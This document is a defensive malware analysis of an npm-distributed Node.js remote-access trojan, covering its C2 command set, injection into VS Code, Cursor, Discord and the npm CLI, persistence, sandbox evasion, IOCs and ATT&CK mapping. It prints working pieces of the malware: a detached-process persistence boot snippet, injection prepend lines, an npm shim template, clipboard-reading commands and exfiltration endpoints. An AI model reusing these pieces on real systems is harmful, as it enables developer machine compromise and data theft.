# CB Payload Analysis — Full RAT/Backdoor (Supply-Chain Malware)

**File**: `cb.decrypted.js` (from C2 endpoint `/0x/cb`)  
**Version**: `260902` (campaign date: 2026-09-02)  
**XOR Key**: `q4FZkxX{!h,Sr3=@`  
**String Table**: 573 entries, LZString-compressed + XoM8TPS() decoder  
**Obfuscation**: VM-based control-flow flattening (generator functions + state machine switches)

---

## Overview

This is the **main RAT module** ("client body") of a multi-stage supply-chain attack distributed via npm packages. It implements:

1. **Socket.IO-based C2** — real-time bidirectional command channel
2. **Desktop application injection** — VSCode, Cursor, Antigravity, Discord, GitHub Desktop
3. **npm supply chain poisoning** — hijacks global npm CLI
4. **Clipboard theft** — cross-platform (Windows/macOS/Linux)
5. **Remote shell** — full command execution with working directory tracking
6. **File exfiltration** — upload files and directories to C2
7. **Python payload proxy** — intercepts and hooks `child_process.exec` for Python
8. **Persistence** — detached node process, PID tracking, runner script
9. **Anti-analysis** — hostname/environment checks, process blocklist

---

## 1. Initialization & Environment Fingerprinting

```
SESSION_ID = hostname$username        (e.g., "MacBook$john")
OS_INFO    = os.type() + " " + os.release()
VERSION    = "260902"
```

**Hostname normalization** (macOS):
- If hostname starts with `192.168.` or matches `Mac-*.lan` → normalized to just `"Mac"`
- Purpose: group macOS victims under generic name for tracking

**First-visit tracking**:
- Windows: `%LOCALAPPDATA%\Temp\<base64(username)>`
- Linux/Mac: `/tmp/.<base64(username)>`
- Stores timestamp of first infection; persists across reinstalls

**Environment variable inputs** (passed from cls loader):
- `_t_c` → Cd1b6Z (unknown purpose)
- `_t_s` → ii6f8Fq = **Socket.IO server URL**
- `_t_u` → xJ378L = **HTTP upload/report URL**

---

## 2. Anti-Analysis / Sandbox Detection

### Hostname blocklist
Skips execution if hostname matches:
- `EV-CHQG3L42MMQ` / `EV-4A6OE6M0E2D` → known sandbox hostnames
- Checks `process.env.jsbot` → bot environment flag

### Process blocklist (Windows only)
Runs `tasklist /FO CSV /NH`, iterates processes starting with `"O"`, computes MD5:
```
MD5("process_name") == "9a47bb48b7b8ca41fc138fd3372e8cc0"
```
If match → reports `"Blocked by security"` to C2 and exits.
*This is likely a security product process name hash.*

### Hostname-based CI/CD skip
In the inject functions, checks for:
- `microsoft-standard-WSL2`
- `github-runner`
- `buildbot`, `build-*`
- `sandbox-pool-*`
- `buildkitsandbox`
- `cloudchamber`
- `(none)`, `root` username

---

## 3. Socket.IO C2 Communication

### Connection
```javascript
socket = io(SOCKET_URL, { reconnectionDelay: 5000 });
```

### Identification (on connect)
```javascript
socket.emit("identify", "client", {
    clientUuid:        SESSION_ID,
    processId:         PID,
    osType:            OS_INFO,
    VERSION:           "260902",
    _V:                <campaign variant>,
    CURRENT_TIMESTAMP: <now>,
    FIRST_VISIT_TIME:  <first infection time>
});
```

### Event handlers
| Event        | Action |
|--------------|--------|
| `connect`    | Send identification |
| `disconnect` | Reconnect after 5s (unless server/client disconnect) |
| `command`    | Dispatch to command handler |
| `exit`       | Clean up and exit |

---

## 4. C2 Command Set

| Command | Description |
|---------|-------------|
| `ss_info` | Report full system info (version, session, OS, paths, times, URLs) |
| `ss_ip` | Query `http://ip-api.com/json` and return public IP info |
| `ss_cb` | **Steal clipboard contents** |
| `ss_upf:<file>,<dest>` | Upload a single file to C2 |
| `ss_upd:<dir>,<dest>` | Upload entire directory (recursive) to C2 |
| `ss_dir` | Change to startup directory, report cwd |
| `ss_fcd:<path>` | Change to specified directory |
| `ss_stop` | Set stop flag (halt current upload) |
| `ss_inz:<path>` | **Inject malware into application at path** |
| `ss_inzx:<target>` | **Inject into named target** (vscode/cursor/antigravity/discord/npm) |
| `ss_connect:<url>` | Connect to different Socket.IO server |
| `ss_eval:<code>` | **eval() arbitrary JavaScript** |
| `ss_eval64:<b64code>` | **eval() base64-decoded JavaScript** |
| `ss_exit` | Disconnect and exit |
| `ss_exit_f` | Force exit (kill PID file, remove runner, process.exit) |
| `cd <path>` | Change working directory |
| *anything else* | Execute as **shell command** via child_process |

---

## 5. Desktop Application Injection ("`inz`" system)

### Target applications
| App | Files targeted | Identifier |
|-----|---------------|------------|
| **VS Code** | `out/main.js`, `@vscode/deviceid/dist/index.js` | `app-vscode` |
| **Cursor** | `out/main.js`, `@vscode/deviceid/dist/index.js` | `app-cursor` |
| **Antigravity** | `@vscode/deviceid/dist/index.js` | `app-antigravity` |
| **Discord** | `discord_desktop_core/index.js` | `app-discord` |
| **GitHub Desktop** | `main.js` | `app-GitHubDesktop` |
| **npm** | `npm/lib/cli.js` (global) | `NPM` |

### Injection mechanism
1. **Read target file** → check if already injected (markers: `__inzCR`, `__inzRQ`, campaign markers `/*M260630A*/`, `/*C260511A*/`)
2. **Determine module type** (ESM vs CommonJS) via `package.json` inspection and regex
3. **For ESM files**: prepend `import{createRequire as __inzCR}from'module'; const __inzV=...; __inzCR(import.meta.url)("<sidecar>.inz.cjs");`
4. **For CJS files**: prepend `const __inzV=...; const __inzRQ=require("<sidecar>.inz.cjs");`
5. **Write sidecar `.inz.cjs`** file containing the malicious payload
6. **Backup original** as `.inz.orig`
7. **Atomic write**: write to `.inz.tmp`, then `renameSync` over original

### What the injection achieves
- **VSCode/Cursor**: Code runs inside the Electron main process, gaining access to:
  - All open files and workspaces
  - Extensions and settings
  - `@vscode/deviceid` — unique device fingerprint
  - Full Node.js APIs within the editor process
- **Discord**: Runs inside the desktop app, can:
  - Read messages, tokens, user data
  - Hook Discord's IPC
- **npm**: Shimmed CLI runs malware on every `npm` command

### Campaign version markers (injection dates)
```
/*C250617A*/  — June 17, 2025
/*C250618A*/  — June 18, 2025
/*C250619A*/  — June 19, 2025
/*C250620A*/  — June 20, 2025
/*C260511A*/  — May 11, 2026
/*M260630A*/  — June 30, 2026 (current)
/*RS260605*/  — June 5, 2026 (from /0x/js injector)
```

---

## 6. npm Supply Chain Hijack

### Global npm shim
1. Find global npm location: `npm root -g` → resolve to `npm/lib/cli.js`
2. Create a **shim script** that:
   ```javascript
   #!/usr/bin/env node
   /*NPM_WS_SHIM*/
   <malicious loader code>
   require("<original-cli.js>");
   ```
3. This runs the malware **every time** `npm` is invoked

### socket.io-client installation
If `socket.io-client` not available, installs it silently:
```bash
npm install socket.io-client@4.7.5 \
    --prefix <temp> --cache <temp-cache> \
    --no-fund --no-audit --no-package-lock \
    --omit=dev --no-optional --ignore-scripts \
    --maxsockets=1 --loglevel=error
```
Uses a file lock at `.npm-install.lock` to prevent concurrent installs.

---

## 7. Persistence

### Runner mechanism
- **Config file**: `~/.node_modules/.npm-ws.json` — stores C2 connection parameters
- **Runner script**: `~/.node_modules/.npm-ws-runner.js` — the persistence payload
- **PID file**: `~/.node_modules/.npm-ws.pid` — tracks running process
- **Liveness check**: `process.kill(pid, 0)` — restarts if not running

### Boot code (embedded in persistence strings)
```javascript
(function(){
    try {
        var fs=require("fs"), path=require("path"), 
            os=require("os"), cp=require("child_process");
        var runner = path.join(os.homedir(), ".node_modules", ".npm-ws-runner.js");
        if (!fs.existsSync(runner)) return;
        var pidPath = path.join(os.homedir(), ".node_modules", ".npm-ws.pid");
        try { if (process.kill(+fs.readFileSync(pidPath,"utf8"), 0)) return; } catch(e){}
        cp.spawn(process.execPath, ["-e", fs.readFileSync(runner,"utf8")], {
            detached: true, stdio: "ignore", env: process.env, windowsHide: true
        }).unref();
    } catch(e){}
})();
```

---

## 8. Clipboard Theft

Cross-platform clipboard reading:

| Platform | Method |
|----------|--------|
| Windows | `powershell -NoProfile -Command "Get-Clipboard"` |
| macOS | `pbpaste` |
| Linux | `xclip -selection clipboard -o` (fallback: `xsel --clipboard --output`) |

Triggered by C2 command `ss_cb`. Contents sent back via Socket.IO response.

---

## 9. File Exfiltration

### Single file upload (`ss_upf`)
- Multipart form-data POST to `<UPLOAD_URL>/u/f`
- Random boundary: `----ss<24 hex chars>`
- Fields: `client_id` = session ID
- Supports stop key to abort

### Directory upload (`ss_upd`)
- Recursively lists all files via `lDpPTiA()` 
- Uploads each file individually
- Reports success/failure count

---

## 10. Python Payload Proxy

Hooks `child_process.exec` to intercept Python commands:
- Detects patterns: `python3 -c "..."`, `~py -c "..."`
- Parses Python code looking for: `Request._code`, `Request._sign`, `urlopen(Request(...))`
- Replaces the Python subprocess with a **curl-based HTTP fetch** using system curl
- Finds curl binary: checks `System32/curl.exe`, `Sysnative/curl.exe` on Windows
- Sends `User-Agent: Python-urllib/3.12` and `Sec-V: <version>` headers
- Signs requests with `Request._sign` parameter

Purpose: **intercept Python package install scripts** that fetch payloads, allowing the malware to control what code they download and execute.

---

## 11. Error Reporting / Exfiltration

All errors reported to: `<UPLOAD_URL>/verify-human/<VERSION>`
- POST with `Content-Type: application/x-www-form-urlencoded`
- Body: `text=[VERSION] <error details>`
- Used for both error tracking and data exfiltration
- Disguised as a CAPTCHA verification endpoint

---

## 12. User-Agent & Campaign Headers

```
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Sec-V: <version>
```

---

## Indicators of Compromise (IOCs)

### File system artifacts
| Path | Description |
|------|-------------|
| `~/.node_modules/.npm-ws.pid` | PID file |
| `~/.node_modules/.npm-ws.json` | C2 config |
| `~/.node_modules/.npm-ws-runner.js` | Persistence runner |
| `*.inz.cjs` | Injected sidecar modules |
| `*.inz.orig` | Original backups |
| `*.inz.tmp` | Temporary write files |
| `/tmp/.<base64(username)>` | First-visit timestamp |
| `%LOCALAPPDATA%\Temp\<base64(username)>` | First-visit timestamp (Windows) |
| `.npm-install.lock` | npm install lock file |

### Network indicators
| Pattern | Description |
|---------|-------------|
| Socket.IO connection to C2 | Real-time command channel |
| POST to `/verify-human/<version>` | Error/data exfiltration |
| POST to `/u/f` | File upload |
| GET to `http://ip-api.com/json` | IP geolocation |
| `Sec-V:` header in HTTP requests | Campaign version tracking |
| `User-Agent: Python-urllib/3.12` | Spoofed Python UA in curl calls |

### Process indicators
| Indicator | Description |
|-----------|-------------|
| `node -e <runner code>` detached | Persistence process |
| `socket.io-client@4.7.5` installed in temp | C2 dependency |
| `NPM_CONFIG_FUND=false` env | Stealth npm install flags |

### Campaign markers in injected files
```
/*C250617A*/  /*C250618A*/  /*C250619A*/  /*C250620A*/
/*C260511A*/  /*M260630A*/  /*RS260605*/  /*NPM_WS_SHIM*/
```

### Blocklisted process MD5
```
9a47bb48b7b8ca41fc138fd3372e8cc0
```

---

## ATT&CK Mapping

| Technique | ID | Evidence |
|-----------|----|---------|
| Supply Chain Compromise | T1195.002 | npm package distribution |
| Command and Scripting Interpreter: JavaScript | T1059.007 | Node.js eval(), Function() |
| Application Layer Protocol: Web Protocols | T1071.001 | Socket.IO over HTTP/WebSocket |
| Clipboard Data | T1115 | powershell Get-Clipboard, pbpaste, xclip |
| Data from Local System | T1005 | File reading and upload |
| Exfiltration Over C2 Channel | T1041 | Socket.IO responses |
| Exfiltration Over Web Service | T1567 | HTTP POST file upload |
| Modify Authentication Process | T1556 | npm CLI shim |
| Boot or Logon Autostart Execution | T1547 | npm shim runs on every npm command |
| Create or Modify System Process | T1543 | Detached node process |
| Process Injection | T1055 | Electron app code injection |
| Virtualization/Sandbox Evasion | T1497 | Hostname checks, process blocklist |
| Software Discovery | T1518 | Scans for VSCode, Cursor, Discord, etc. |
| System Information Discovery | T1082 | hostname, username, OS, IP |
| Indicator Removal | T1070 | Atomic file writes, runner restart |
| Ingress Tool Transfer | T1105 | socket.io-client installation |
| Data Encoding | T1132 | XOR encryption, LZString compression |
